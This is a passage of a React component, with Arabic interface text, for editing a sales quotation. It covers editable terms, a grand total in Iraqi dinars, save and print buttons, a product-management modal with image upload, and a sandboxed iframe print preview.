            {ownTerms && <button type="button" onClick={() => setOwnTerms(null)} style={{ background: 'transparent', color: '#475569', border: '1px solid var(--bd-line)', padding: '6px 12px', borderRadius: '8px', cursor: 'pointer', fontFamily: 'inherit', fontSize: '12px' }}>↺ استرجاع الافتراضية</button>}
          </span>
        </div>
        {terms.map((t, i) => (
          <div key={i} style={{ display: 'flex', gap: '8px', alignItems: 'flex-start', marginBottom: '8px' }}>
            <span style={{ minWidth: '22px', paddingTop: '10px', fontWeight: 700, color: '#47528f' }}>{i + 1}.</span>
            <textarea value={t} rows={2} onChange={(e) => setOwnTerms(terms.map((x, j) => (j === i ? e.target.value : x)))}
              style={{ flex: 1, padding: '8px 12px', border: '1.5px solid var(--bd-line)', borderRadius: '8px', fontSize: '13px', fontFamily: 'inherit', resize: 'vertical' }} />
            <button type="button" title="حذف الشرط" onClick={() => setOwnTerms(terms.filter((_, j) => j !== i))}
              style={{ background: '#fee2e2', color: '#b91c1c', border: 'none', padding: '8px 10px', borderRadius: '8px', cursor: 'pointer', fontFamily: 'inherit' }}>✕</button>
          </div>
        ))}
      </div>

      {/* ===== Grand Total Box ===== */}
      <div style={{
        background: 'linear-gradient(135deg, #1a237e, #283593)',
        borderRadius: '12px', padding: '24px', marginBottom: '20px', textAlign: 'center',
      }}>
        <div style={{ color: 'var(--t-faint)', fontSize: '14px', marginBottom: '8px' }}>الإجمالي الكلي للعرض</div>
        <div style={{ color: '#ffd54f', fontSize: '40px', fontWeight: 800 }}>{fmt(grandTotal)} د.ع</div>
      </div>

      {/* ===== Action Buttons ===== */}
      <div style={{ display: 'flex', gap: '12px', marginBottom: '20px', flexWrap: 'wrap' }}>
        <button onClick={() => setShowProductModal(true)} style={{
          background: 'linear-gradient(135deg, #00695c, #00897b)', color: 'white', border: 'none',
          padding: '14px 24px', borderRadius: '10px', cursor: 'pointer', fontWeight: 700, fontSize: '14px', fontFamily: 'inherit',
          flex: 1, display: 'flex', alignItems: 'center', justifyContent: 'center', gap: '8px',
        }}>📦 إدارة المنتجات</button>
        <button onClick={handleSubmit} disabled={submitting} style={{
          background: 'linear-gradient(135deg, #1565c0, #1976d2)', color: 'white', border: 'none',
          padding: '14px 24px', borderRadius: '10px', cursor: submitting ? 'not-allowed' : 'pointer',
          fontWeight: 700, fontSize: '14px', fontFamily: 'inherit', flex: 1, opacity: submitting ? 0.6 : 1,
          display: 'flex', alignItems: 'center', justifyContent: 'center', gap: '8px',
        }}>💾 {isEdit ? 'حفظ التعديلات' : 'حفظ العرض'}</button>
        {isEdit && id && <QuotationHistoryPicker key={quotationNumber + String(submitting)} quotationId={id} selected={null} onPick={pickVersion} />}
        {returnTo && (
          <button onClick={openPreview} style={{
            background: 'linear-gradient(135deg, #2e7d32, #43a047)', color: 'white', border: 'none',
            padding: '14px 24px', borderRadius: '10px', cursor: 'pointer', fontWeight: 700, fontSize: '14px', fontFamily: 'inherit',
            flex: 1, display: 'flex', alignItems: 'center', justifyContent: 'center', gap: '8px',
          }}>✓ تم — معاينة العرض</button>
        )}
        {isEdit && (
          <button onClick={() => navigate('/quotations')} style={{
            background: '#607d8b', color: 'white', border: 'none',
            padding: '14px 24px', borderRadius: '10px', cursor: 'pointer', fontWeight: 700, fontSize: '14px', fontFamily: 'inherit',
            flex: 1, display: 'flex', alignItems: 'center', justifyContent: 'center', gap: '8px',
          }}>↩ رجوع لقائمة العروض</button>
        )}
        <button onClick={() => handlePrint(true)} style={{
          background: 'linear-gradient(135deg, #e65100, #ef6c00)', color: 'white', border: 'none',
          padding: '14px 24px', borderRadius: '10px', cursor: 'pointer', fontWeight: 700, fontSize: '14px', fontFamily: 'inherit',
          flex: 1, display: 'flex', alignItems: 'center', justifyContent: 'center', gap: '8px',
        }}>🖨️ طباعة مع صور</button>
        <button onClick={() => handlePrint(false)} style={{
          background: 'linear-gradient(135deg, #546e7a, #78909c)', color: 'white', border: 'none',
          padding: '14px 24px', borderRadius: '10px', cursor: 'pointer', fontWeight: 700, fontSize: '14px', fontFamily: 'inherit',
          flex: 1, display: 'flex', alignItems: 'center', justifyContent: 'center', gap: '8px',
        }}>🖨️ طباعة بدون صور</button>
      </div>

      {/* ===== Status Message ===== */}
      {statusMsg && (
        <div style={{
          padding: '14px 20px', borderRadius: '10px', textAlign: 'center', fontWeight: 700, fontSize: '14px',
          marginBottom: '20px',
          background: statusMsg.type === 'ok' ? '#e8f5e9' : '#ffebee',
          color: statusMsg.type === 'ok' ? '#2e7d32' : '#c62828',
          border: `1px solid ${statusMsg.type === 'ok' ? '#a5d6a7' : '#ef9a9a'}`,
        }}>{statusMsg.text}</div>
      )}

      {/* ===== Product Manager Modal ===== */}
      {showProductModal && (
        <div onClick={(e) => { if (e.target === e.currentTarget) setShowProductModal(false) }}
          style={{ position: 'fixed', inset: 0, background: 'rgba(0,0,0,0.5)', display: 'flex', alignItems: 'center', justifyContent: 'center', zIndex: 9999 }}>
          <div style={{ background: 'var(--sf-card)', borderRadius: '14px', width: '100%', maxWidth: '740px', margin: 'auto', overflow: 'hidden', boxShadow: '0 20px 60px rgba(0,0,0,0.25)', maxHeight: '90vh', overflowY: 'auto' }}>
            <div style={{
              background: 'linear-gradient(135deg, #1a237e, #283593)', color: '#fff',
              padding: '20px 26px', display: 'flex', justifyContent: 'space-between', alignItems: 'center',
            }}>
              <h3 style={{ margin: 0, fontSize: '16px', fontWeight: 700 }}>📦 إدارة قاعدة بيانات المنتجات</h3>
              <button onClick={() => setShowProductModal(false)} style={{
                background: 'rgba(255,255,255,0.15)', border: 'none', color: '#fff',
                width: '34px', height: '34px', borderRadius: '50%', cursor: 'pointer', fontSize: '16px', fontFamily: 'inherit',
              }}>✕</button>
            </div>
            <div style={{ padding: '24px' }}>
              {/* Add form */}
              <div style={{ background: 'var(--sf-sunken)', border: '1px solid var(--bd-line)', borderRadius: '10px', padding: '20px', marginBottom: '24px' }}>
                <div style={{ fontSize: '14px', fontWeight: 700, color: 'var(--t-title-alt)', marginBottom: '14px', paddingBottom: '10px', borderBottom: '2px solid var(--bd-line)' }}>
                  ➕ إضافة منتج جديد
                </div>
                <div style={{ display: 'grid', gridTemplateColumns: '1fr 1fr', gap: '14px' }}>
                  <div>
                    <label style={{ display: 'block', fontSize: '13px', fontWeight: 600, color: 'var(--t-body)', marginBottom: '6px' }}>
                      <span className="text-t-danger">*</span> اسم المنتج
                    </label>
                    <input value={pmName} onChange={(e) => setPmName(e.target.value)} placeholder="مثال: لوح شمسي 400 واط" style={inputStyle({})} />
                  </div>
                  <div>
                    <label style={{ display: 'block', fontSize: '13px', fontWeight: 600, color: 'var(--t-body)', marginBottom: '6px' }}>وحدة القياس</label>
                    <input value={pmUnit} onChange={(e) => setPmUnit(e.target.value)} style={inputStyle({})} />
                  </div>
                  <div>
                    <label style={{ display: 'block', fontSize: '13px', fontWeight: 600, color: 'var(--t-body)', marginBottom: '6px' }}>السعر الافتراضي (د.ع)</label>
                    <input type="number" min={0} value={pmPrice} onChange={(e) => setPmPrice(Number(e.target.value))} style={inputStyle({})} />
                  </div>
                  <div style={{ gridColumn: '1 / -1' }}>
                    <label style={{ display: 'block', fontSize: '13px', fontWeight: 600, color: 'var(--t-body)', marginBottom: '6px' }}>صورة المنتج (اختياري)</label>
                    <label
                      onDragOver={(e) => { e.preventDefault(); setPmDrag(true) }}
                      onDragLeave={() => setPmDrag(false)}
                      onDrop={(e) => { e.preventDefault(); setPmDrag(false); takeImageFile(e.dataTransfer.files?.[0]) }}
                      style={{
                        display: 'flex', alignItems: 'center', gap: 14, padding: '14px 16px', cursor: 'pointer',
                        border: `2px dashed ${pmDrag ? '#283593' : 'var(--bd-line)'}`, borderRadius: 10,
                        background: pmDrag ? 'rgba(40,53,147,0.08)' : 'var(--sf-card)', transition: 'all .15s',
                      }}
                    >
                      <input type="file" accept="image/*" onChange={handleImageUpload} style={{ display: 'none' }} />
                      {pmImage
                        ? <img src={fileUrl(pmImage)} alt="" style={{ width: 72, height: 72, objectFit: 'contain', borderRadius: 8, border: '1px solid var(--bd-line)', background: '#fff' }} />
                        : <span style={{ fontSize: 30 }}>🖼️</span>}
                      <span style={{ fontSize: 13, color: 'var(--t-body)', lineHeight: 1.7 }}>
                        <b>اسحب الصورة هنا</b> أو <b>الصق سكرين شوت (Ctrl+V)</b>
                        <br />أو اضغط حتى تختار ملف
                      </span>
                      {pmImage && (
                        <button type="button" onClick={(e) => { e.preventDefault(); setPmImage('') }}
                          style={{ marginInlineStart: 'auto', border: 'none', background: 'transparent', color: 'var(--t-danger)', cursor: 'pointer', fontSize: 13, fontFamily: 'inherit' }}>
                          ✕ إزالة الصورة
                        </button>
                      )}
                    </label>
                  </div>
                </div>
                <button onClick={handlePmSave} disabled={pmSaving} style={{
                  width: '100%', padding: '13px', marginTop: '14px', opacity: pmSaving ? 0.5 : 1,
                  background: 'linear-gradient(135deg, #1a237e, #283593)', color: '#fff', border: 'none',
                  borderRadius: '8px', fontSize: '14px', fontWeight: 700, cursor: 'pointer', fontFamily: 'inherit',
                }}>💾 حفظ المنتج في القاعدة</button>
                {pmStatus && <div style={{ textAlign: 'center', fontSize: '13px', fontWeight: 600, marginTop: '10px' }}>{pmStatus}</div>}
              </div>
              {/* Products list */}
              <div>
                <div style={{ fontSize: '14px', fontWeight: 700, color: 'var(--t-title-alt)', marginBottom: '14px', paddingBottom: '10px', borderBottom: '2px solid var(--bd-line)', display: 'flex', alignItems: 'center', gap: '10px' }}>
                  المنتجات المخزونة <span style={{ background: '#1a237e', color: '#fff', padding: '2px 12px', borderRadius: '20px', fontSize: '12px' }}>{products.length}</span>
                </div>
                {products.length === 0 ? (
                  <div style={{ textAlign: 'center', color: 'var(--t-faint)', padding: '30px' }}>
                    <div style={{ fontSize: '36px', marginBottom: '8px' }}>📦</div>لا توجد منتجات بعد!
                  </div>
                ) : (
                  <div style={{ display: 'grid', gridTemplateColumns: 'repeat(auto-fill, minmax(130px, 1fr))', gap: '12px' }}>
                    {products.map((p) => (
                      <div key={p.id} style={{ background: 'var(--sf-card)', border: '1px solid var(--bd-line)', borderRadius: '10px', overflow: 'hidden', textAlign: 'center' }}>
                        {p.imageBase64 ? (
                          <img src={fileUrl(p.imageBase64)} style={{ width: '100%', height: 90, objectFit: 'contain', background: 'var(--sf-sunken)' }} />
                        ) : (
                          <div style={{ width: '100%', height: '90px', background: 'linear-gradient(135deg, #e8eaf6, #f5f7ff)', display: 'flex', alignItems: 'center', justifyContent: 'center', fontSize: '32px' }}>📦</div>
                        )}
                        <div style={{ padding: '8px 6px' }}>
                          <div style={{ fontWeight: 700, fontSize: '12px', color: 'var(--t-title-alt)' }}>{p.name}</div>
                          <div style={{ fontSize: '10px', color: 'var(--t-muted)' }}>{p.unit || 'قطعة'}</div>
                          <div style={{ fontSize: '11px', color: 'var(--t-success)', fontWeight: 700, marginTop: '2px' }}>{fmt(p.defaultPrice ?? 0)} د.ع</div>
                          <button onClick={() => handlePmDelete(p.id)} style={{
                            background: '#c62828', color: '#fff', border: 'none', padding: '5px 0',
                            borderRadius: '5px', cursor: 'pointer', fontSize: '11px', fontFamily: 'inherit',
                            marginTop: '6px', width: 'calc(100% - 12px)',
                          }}>🗑 حذف</button>
                        </div>
                      </div>
                    ))}
                  </div>
                )}
              </div>
            </div>
          </div>
        </div>
      )}
      </>
      )}

      {/* معاينة العرض — نفس النسخة الي تنطبع بالضبط، للاطلاع فقط (مثل PDF).
          التعديل ما يصير من هنا: يغلق المعاينة ويرجع للنموذج. */}
      {previewHtml && (
        <div style={{
          position: 'fixed', inset: 0, zIndex: 3000, background: 'rgba(0,0,0,0.6)',
          display: 'flex', flexDirection: 'column', padding: '16px', gap: '12px',
        }}>
          <div style={{
            display: 'flex', flexWrap: 'wrap', gap: '8px', justifyContent: 'center',
            background: 'var(--sf-card)', padding: '12px', borderRadius: '12px',
          }}>
            <span style={{ fontWeight: 800, color: 'var(--t-title)', alignSelf: 'center', marginLeft: 'auto' }}>
              👁️ معاينة العرض (نسخة الطباعة){viewSnap && <span style={{ color: '#6a1b9a' }}> — نسخة {viewSnap.version} القديمة (للعرض فقط)</span>}
            </span>
            {isEdit && id && <QuotationHistoryPicker quotationId={id} selected={viewSnap?.version ?? null} onPick={pickVersion} />}
            <button onClick={() => { setPreviewHtml(null); setViewSnap(null) }} style={{
              background: '#1565c0', color: 'white', border: 'none', padding: '10px 18px',
              borderRadius: '8px', cursor: 'pointer', fontWeight: 700, fontFamily: 'inherit',
            }}>✏️ تعديل هذا العرض</button>
            <button onClick={() => { setPreviewHtml(null); navigate('/quotations/new' + (returnTo ? `?returnTo=${encodeURIComponent(returnTo)}` : '')); window.location.reload() }} style={{
              background: '#00838f', color: 'white', border: 'none', padding: '10px 18px',
              borderRadius: '8px', cursor: 'pointer', fontWeight: 700, fontFamily: 'inherit',
            }}>➕ عرض سعر جديد</button>
            <button onClick={() => handlePrint(true, viewSnap?.snap ?? null)} style={{
              background: '#e65100', color: 'white', border: 'none', padding: '10px 18px',
              borderRadius: '8px', cursor: 'pointer', fontWeight: 700, fontFamily: 'inherit',
            }}>🖨️ طباعة</button>
            <button onClick={() => { setPreviewHtml(null); setViewSnap(null); navigate(returnTo || '/quotations') }} style={{
              background: '#475569', color: 'white', border: 'none', padding: '10px 18px',
              borderRadius: '8px', cursor: 'pointer', fontWeight: 700, fontFamily: 'inherit',
            }}>→ رجوع</button>
            {returnTo && (
              <button onClick={() => navigate(returnTo)} style={{
                background: '#2e7d32', color: 'white', border: 'none', padding: '10px 18px',
                borderRadius: '8px', cursor: 'pointer', fontWeight: 700, fontFamily: 'inherit',
              }}>✓ رجوع لإدارة المشاريع</button>
            )}
          </div>
          <iframe
            title="معاينة عرض السعر"
            // sandbox بدون allow-scripts: المحتوى ثابت وما يحتاج جافاسكربت،
            // فحتى لو تسرّب وسم خبيث ما ينفّذ، وما يقدر يوصل لـlocalStorage
            // ولا لكوكيز الصفحة الأم (طبقة دفاع ثانية بعد التهريب).
            sandbox=""
            srcDoc={previewHtml}
            style={{ flex: 1, width: '100%', border: 'none', borderRadius: '12px', background: 'var(--sf-card)' }}
          />
        </div>
      )}
    </div>
  )
}

function inputStyle(opts: { bg?: string; fw?: number; color?: string; ta?: React.CSSProperties['textAlign'] }): React.CSSProperties {
  return {
    width: '100%', padding: '11px 13px', border: '1.5px solid var(--bd-line)', borderRadius: '8px',
    fontSize: '14px', fontFamily: 'inherit', background: opts.bg || '#fff',
    boxSizing: 'border-box', outline: 'none',
    fontWeight: opts.fw, color: opts.color, textAlign: opts.ta,
  }
}

const thStyle = (opts: { width: string }): React.CSSProperties => ({
  background: '#1a237e', color: 'white', padding: '10px 8px',
  fontSize: '13px', fontWeight: 700, textAlign: 'center', width: opts.width,
})

const customerFieldStyle = (hasBorderLeft: boolean): React.CSSProperties => ({
  padding: '14px 18px',
  borderLeft: hasBorderLeft ? '1px solid var(--bd-line)' : 'none',
})

const customerLabelStyle: React.CSSProperties = {
  display: 'block', fontSize: '12px', fontWeight: 600, color: 'var(--t-muted)', marginBottom: '6px',
}

const customerInputStyle: React.CSSProperties = {
  width: '100%', padding: '10px 0', border: 'none', borderBottom: '1.5px solid var(--bd-line)',
  fontSize: '14px', fontFamily: 'inherit', outline: 'none', background: 'transparent',
}

const tableInputStyle: React.CSSProperties = {
  width: '100%', padding: '8px 10px', border: '1px solid var(--bd-line)', borderRadius: '6px',
  fontSize: '13px', fontFamily: 'inherit', outline: 'none', boxSizing: 'border-box',
  textAlign: 'center',
}
